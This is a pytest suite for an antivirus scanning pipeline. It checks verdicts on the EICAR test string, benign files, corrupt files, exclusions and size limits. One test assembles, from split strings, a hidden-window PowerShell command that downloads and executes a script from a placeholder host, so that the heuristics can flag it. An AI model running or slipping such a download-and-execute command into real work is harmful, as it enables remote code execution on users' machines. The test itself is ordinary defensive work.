"""End-to-end pipeline tests (benign fixtures + runtime-built EICAR only)."""
from __future__ import annotations

import hashlib
import sys

import pytest

from aegis.config import Settings
from aegis.engine import pipeline
from aegis.engine.ml import MLModel
from aegis.engine.signatures import SignatureDB
from aegis.models import Verdict


def eicar() -> bytes:
    return ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-" + "TEST-FILE!$H+H*").encode()


SELFTEST = b"AEGIS-HASH-SELFTEST"  # bundled hash rule; unknown to other AV products


def write_eicar(path):
    try:
        path.write_bytes(eicar())
        with open(path, "rb") as fh:
            fh.read()
    except OSError as exc:
        pytest.skip(f"EICAR file blocked by the host antivirus ({exc.__class__.__name__})")
    return path


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "userdata"))
    settings = Settings(tmp_path / "settings.json")
    return settings, SignatureDB()


def test_signature_hit_file_is_malicious(tmp_path, env):
    settings, db = env
    p = tmp_path / "selftest.bin"
    p.write_bytes(SELFTEST)
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.MALICIOUS and f.threat_name == "Aegis-Hash-SelfTest"
    assert f.category == "test-file" and f.sha256 == hashlib.sha256(SELFTEST).hexdigest()


def test_eicar_is_malicious(tmp_path, env):
    settings, db = env
    p = write_eicar(tmp_path / "eicar_test.txt")
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.MALICIOUS
    assert f.threat_name == "EICAR-Test-File" and f.category == "test-file"
    assert f.sha256 == hashlib.sha256(eicar()).hexdigest() and f.size == len(eicar())
    assert "signature" in f.layers


def test_clean_text_file(tmp_path, env):
    settings, db = env
    p = tmp_path / "readme.txt"
    p.write_text("Aegis Shield test fixture. Nothing to see here.\n" * 50)
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.CLEAN and f.score < 50
    assert f.layers["heuristic"].score == 0


def test_benign_python_files_are_clean(env):
    settings, db = env
    import aegis.engine.verdict as v
    import aegis.models as m
    for path in (v.__file__, m.__file__, pipeline.__file__):
        f = pipeline.analyze_file(path, settings, db)
        assert f.verdict is Verdict.CLEAN, (path, f.reasons)


def test_python_interpreter_pe_not_malicious(env):
    settings, db = env
    f = pipeline.analyze_file(sys.executable, settings, db)
    assert f.verdict in (Verdict.CLEAN, Verdict.SUSPICIOUS)
    assert f.verdict is not Verdict.MALICIOUS


def test_downloader_script_is_flagged_but_never_auto_malicious_without_agreement(tmp_path, env):
    settings, db = env
    dl = "(New-Object Net.Web" + "Client).Download" + "String('http://example.invalid/a')"
    text = "powershell -w hid" + "den -nop -c \"" + "I" + "EX " + dl + "\"\n"
    p = tmp_path / "update.ps1"
    p.write_text(text)
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict in (Verdict.SUSPICIOUS, Verdict.MALICIOUS)
    assert f.reasons and f.threat_name
    # with ML disabled the heuristic layer alone may never yield MALICIOUS
    f2 = pipeline.analyze_file(p, settings, db, use_ml=False)
    assert f2.verdict is not Verdict.MALICIOUS
    assert "ml" not in f2.layers


def test_corrupt_and_odd_files_do_not_crash(tmp_path, env):
    settings, db = env
    cases = {"a.exe": b"MZ\x00\x01" + b"\xff" * 300, "b.dll": b"MZ", "c.ps1": b"\xff\xfe\x00\xd8garbage",
             "d.js": bytes(range(256)) * 20, "e.bin": b"\x00"}
    for name, data in cases.items():
        p = tmp_path / name
        p.write_bytes(data)
        f = pipeline.analyze_file(p, settings, db)
        assert f.verdict in (Verdict.CLEAN, Verdict.SUSPICIOUS), (name, f.reasons)


def test_missing_file_is_error(tmp_path, env):
    settings, db = env
    f = pipeline.analyze_file(tmp_path / "gone.exe", settings, db)
    assert f.verdict is Verdict.ERROR


def test_empty_file(tmp_path, env):
    settings, db = env
    p = tmp_path / "empty.exe"
    p.write_bytes(b"")
    assert pipeline.analyze_file(p, settings, db).verdict is Verdict.CLEAN


def test_exclusions(tmp_path, env):
    settings, db = env
    d = tmp_path / "excluded_dir"
    d.mkdir()
    p = d / "selftest.com"
    p.write_bytes(SELFTEST)
    assert pipeline.analyze_file(p, settings, db).verdict is Verdict.MALICIOUS
    settings.update({"exclusions": {"paths": [str(d)]}})
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.CLEAN and "Excluded" in f.reasons[0]

    settings.update({"exclusions": {"paths": [], "extensions": ["com"]}})
    assert pipeline.analyze_file(p, settings, db).verdict is Verdict.CLEAN

    settings.update({"exclusions": {"paths": [], "extensions": [],
                                    "hashes": [hashlib.sha256(SELFTEST).hexdigest()]}})
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.CLEAN and "hash" in f.reasons[0]

    settings.update({"exclusions": {"paths": [str(tmp_path / "*.com")], "extensions": [], "hashes": []}})
    q = tmp_path / "x.com"
    q.write_bytes(SELFTEST)
    assert pipeline.analyze_file(q, settings, db).verdict is Verdict.CLEAN


def test_max_size_skip(tmp_path, env):
    settings, db = env
    settings.update({"scan": {"max_file_mb": 0.001}})  # ~1 KB
    p = tmp_path / "big.txt"
    p.write_bytes(b"x" * 5000)
    f = pipeline.analyze_file(p, settings, db)
    assert f.verdict is Verdict.CLEAN and "Skipped" in f.reasons[0]


def test_toggles_and_missing_model(tmp_path, env):
    settings, db = env
    p = tmp_path / "t.ps1"
    p.write_text("Write-Host 'hi'\n")
    settings.update({"protection": {"ml": False}, "scan": {"heuristics": False}})
    f = pipeline.analyze_file(p, settings, db)
    assert set(f.layers) == {"signature"} and f.verdict is Verdict.CLEAN
    f = pipeline.analyze_file(p, None, db, model=MLModel())  # unavailable model -> layer skipped
    assert "ml" not in f.layers and f.verdict is Verdict.CLEAN


def test_plain_dict_settings_and_defaults(tmp_path, env):
    _, db = env
    p = tmp_path / "e.bin"
    p.write_bytes(SELFTEST)
    assert pipeline.analyze_file(p, {"scan": {"max_file_mb": 5}}, db).verdict is Verdict.MALICIOUS
    assert pipeline.analyze_file(p).verdict is Verdict.MALICIOUS  # default sigdb/model
